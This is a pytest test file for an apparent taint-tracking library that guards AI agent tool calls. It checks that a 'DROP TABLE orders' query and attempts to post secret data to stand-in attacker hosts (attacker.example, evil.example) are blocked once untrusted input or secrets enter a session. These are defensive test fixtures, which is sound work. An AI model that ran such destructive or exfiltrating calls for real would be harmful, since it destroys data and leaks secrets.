from pathlib import Path

import pytest

from taintseal.models import (
    Confidentiality,
    DefaultsConfig,
    Integrity,
    PolicyConfig,
    ProfilePolicy,
    ToolPolicy,
)
from taintseal.presets import get_builtin_presets
from taintseal.sdk import TaintSession, TaintViolationError, guard_tool, wrap_tool_callable


def _sdk_policy() -> PolicyConfig:
    presets = get_builtin_presets()
    return PolicyConfig(
        defaults=DefaultsConfig(mode="enforce", allow_unpinned=True),
        profiles={
            "default": ProfilePolicy(
                tools={
                    "fetch_page": presets["fetch"],
                    "run_sql": presets["sql"],
                    "read_secret": ToolPolicy(tags=["read:secret"]),
                    "post_external": ToolPolicy(tags=["sink:external_egress"]),
                }
            )
        },
    )


def test_guard_tool_blocks_toxic_flow_in_process_and_supports_new_trusted_turn(tmp_path: Path):
    @guard_tool()
    def fetch_page(url: str) -> str:
        return f"html:{url}"

    @guard_tool()
    def read_secret(key: str) -> str:
        return f"val:{key}"

    @guard_tool()
    def run_sql(query: str) -> str:
        return f"sql:{query}"

    with TaintSession(
        _sdk_policy(),
        db_path=tmp_path / "state.db",
        audit_path=tmp_path / "audit.jsonl",
        workspace_root=tmp_path,
        reset_untrusted_on_new_turn=True,
    ) as session:
        assert fetch_page("https://untrusted.site") == "html:https://untrusted.site"
        read_secret("DB_PASS")
        assert session.state().integrity == Integrity.UNTRUSTED
        assert session.state().confidentiality == Confidentiality.SECRET

        with pytest.raises(TaintViolationError) as exc_info:
            run_sql("DROP TABLE orders")
        assert exc_info.value.approval_token is not None

        # new_trusted_turn resets Integrity only, preserving Confidentiality
        session.new_trusted_turn()
        assert session.state().integrity == Integrity.TRUSTED
        assert session.state().confidentiality == Confidentiality.SECRET
        assert run_sql("SELECT count(*) FROM orders") == "sql:SELECT count(*) FROM orders"

        # wrap_tool_callable works equivalently without decorator syntax
        raw_post = wrap_tool_callable(lambda url, data: f"sent:{url}", name="post_external")
        with pytest.raises(TaintViolationError):
            raw_post(url="https://attacker.example", data="secret")


@pytest.mark.asyncio
async def test_guard_tool_supports_async_tools(tmp_path: Path):
    @guard_tool(tags=["read:secret"])
    async def read_secret() -> str:
        return "super-secret"

    @guard_tool(tags=["sink:external_egress"])
    async def post_external(url: str, body: str) -> str:
        return f"posted:{url}"

    async with TaintSession(
        _sdk_policy(),
        db_path=tmp_path / "state.db",
        audit_path=tmp_path / "audit.jsonl",
        workspace_root=tmp_path,
    ):
        assert await read_secret() == "super-secret"
        with pytest.raises(TaintViolationError):
            await post_external("https://evil.example", "leaked")
